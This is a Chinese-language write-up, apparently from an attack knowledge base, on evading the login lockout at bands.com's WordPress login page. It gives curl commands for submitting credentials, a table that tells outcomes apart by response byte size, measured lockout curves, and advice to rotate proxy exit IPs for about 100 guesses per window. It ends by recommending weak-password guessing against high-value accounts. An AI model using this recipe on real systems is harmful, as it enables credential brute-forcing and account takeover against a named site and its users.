# bands.com /wp-login.php 登录锁定：6 次/单出口 IP，换 IP 立即重置

## 结论
- 锁定维度 = **(归一化后账号, 出口 IP)**：同一账号在同一出口第 6 次失败即 1951B 锁定页；换出口 IP 后同一账号立即回到普通失败页。
- 无 captcha、无账号级锁定、无全局失败限速；边缘 nginx 不按失败次数封（40 次连续失败 0 次 403/548B）。
- 容量：单窗口 6 次/出口，其中前 5 次是真实口令校验 → N 条出口 ≈ 5N 次有效猜测；滑动窗口数十秒自动释放，可循环。平台 20 出口 ≈ 100 次/窗口。

## 前置条件
1. 目标为 WordPress VIP + 主题自定义登录处理器（登录面 `https://bands.com/wp-login.php`）。
2. 需要**能被真实校验的账号串**（经 `/get/?offer=join` 自注册，或已知有效邮箱登录名）。不存在用户只会拿到 7458B 页，不消耗额度也不算有效猜测。
3. 多出口 IP（代理池）。每个出口单独记账，必须记录节点名以便复用/排除污染节点。
4. 节奏：≥3s 间隔、单线程，避免边缘信誉封禁自伤。

## 基线
```bash
curl -s -c cj -A "$ARTEX_UA" https://bands.com/wp-login.php -o base.html -w '%{http_code} %{size_download}\n'
# 期望 200 7159  （cookie 罐里应有 wordpress_test_cookie）
```

## 投递
```bash
curl -s -b cj -c cj -A "$ARTEX_UA" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'log=<有效账号串>' \
  --data-urlencode 'pwd=<错误口令>' \
  --data 'wp-submit=Log+In&testcookie=1' \
  --data-urlencode 'redirect_to=https://bands.com/wp-admin/' \
  https://bands.com/wp-login.php -o r.html -w '%{http_code} %{size_download}\n'
```
每条出口先 GET 一次刷新 cookie，再投 POST。

## 判据（按字节数分流，别只看状态码——全程都是 200）
| 响应 | 含义 |
|---|---|
| 200 / **7487B**，正文 `The username/email address or password is incorrect.` | 口令被真实校验，本次计 1 次有效猜测 |
| 200 / **1951B**，正文 `You have exceeded the login limit. Please wait a few minutes and try again.` | 本出口额度用尽（第 6 次起），无 captcha、无倒计时 |
| 302 + `Set-Cookie: wordpress_logged_in*` | 命中口令，会话可用 |
| 200 / 7458B、7445B、7410B | 用户不存在 / 参数未归一化 / 未进入口令校验 —— 不是有效猜测，也几乎不消耗额度 |
| **403 / 548B** | 该出口边缘信誉封禁（与失败次数无关），换节点，不要当锁定向 |

## 实测曲线（固定出口）
```
GET  /wp-login.php            -> 200 / 7159B
W01..W05 错口令 POST          -> 200 / 7487B  "incorrect"
W06..W40 继续同串错口令       -> 200 / 1951B  "You have exceeded the login limit"
期间 403/548B 次数            -> 0
```

## 换出口验证（关键一步）
```
代理池切 GW-16 -> GW-18
GET  /wp-login.php            -> 200 / 7159B
POST 同一账号串 1 次错口令    -> 200 / 7487B  "incorrect"   # 锁定已被清除
```
这一步是「按出口 IP 记账」的直接证据；只看第 6 次出现 1951B 无法区分「账号级锁定」和「IP 级锁定」。

## 与既有知识的关系（重要，别重复走弯路）
- 库内 `bands-wp-login-limit-not-per-submitted-string`（id=942，negative）已证明：Unicode 空白/零宽/大小写/HPP 变体**不能**放大额度，锁定键含归一化后的账号。本条补上另一半：键里**还含出口 IP**。二者合起来是复合键 `(归一化账号, 出口 IP)`。
- id=942 同时观察到连续失败后出口会被 nginx 直接 403（548B）。本条 40 次连续失败 0 次 548B，说明边缘 403 是**出口信誉**问题（已被污染的节点短时封），不是失败次数阈值闸门——所以边缘层不构成速率上限，也不能用来判锁定。
- 与 `wordpress-vip-per-username-登录限速键大小写敏感且不含出口-ip`（id=730，money.com）不同产品形态：那里 KV 键是用户名且不含 IP，可大小写轮转；bands.com 这个处理器是账号+IP，需换出口。审计前先确认目标属哪种。

## 失败常见原因
1. **没先 GET / 没带 testcookie** → 7458/7410B，请求根本没进口令校验，白跑。
2. **用了不存在的账号** → 7458B，看起来像「登录失败」，但既不算猜测也不触发锁定，会低估/高估额度。
3. **只在一个 IP 上死投** → 第 6 次后恒 1951B，误判「账号被锁死」；实际数十秒滑动窗口自动释放，且换 IP 立即清零。
4. **复用已污染出口** → 403/548B，被误读成 WAF/全局封禁而放弃。
5. **并发/间隔 <3s** → 出口信誉被封，自己把可用出口打掉。

## 影响与利用建议
- 单窗口额度 5×出口数，20 出口 ≈ 100 次；配额可循环，足以对高价值账号做定点弱口令/常见口令表比对。
- 命中后注意站点还有 Two Factor（Automattic Two Factor 0.14.2 在本站存在，见库内对应条目）：`wp-login.php` 拿到密码不一定直接进后台，需按二次因子条目继续验证，别把 302 直接当「进后台」。
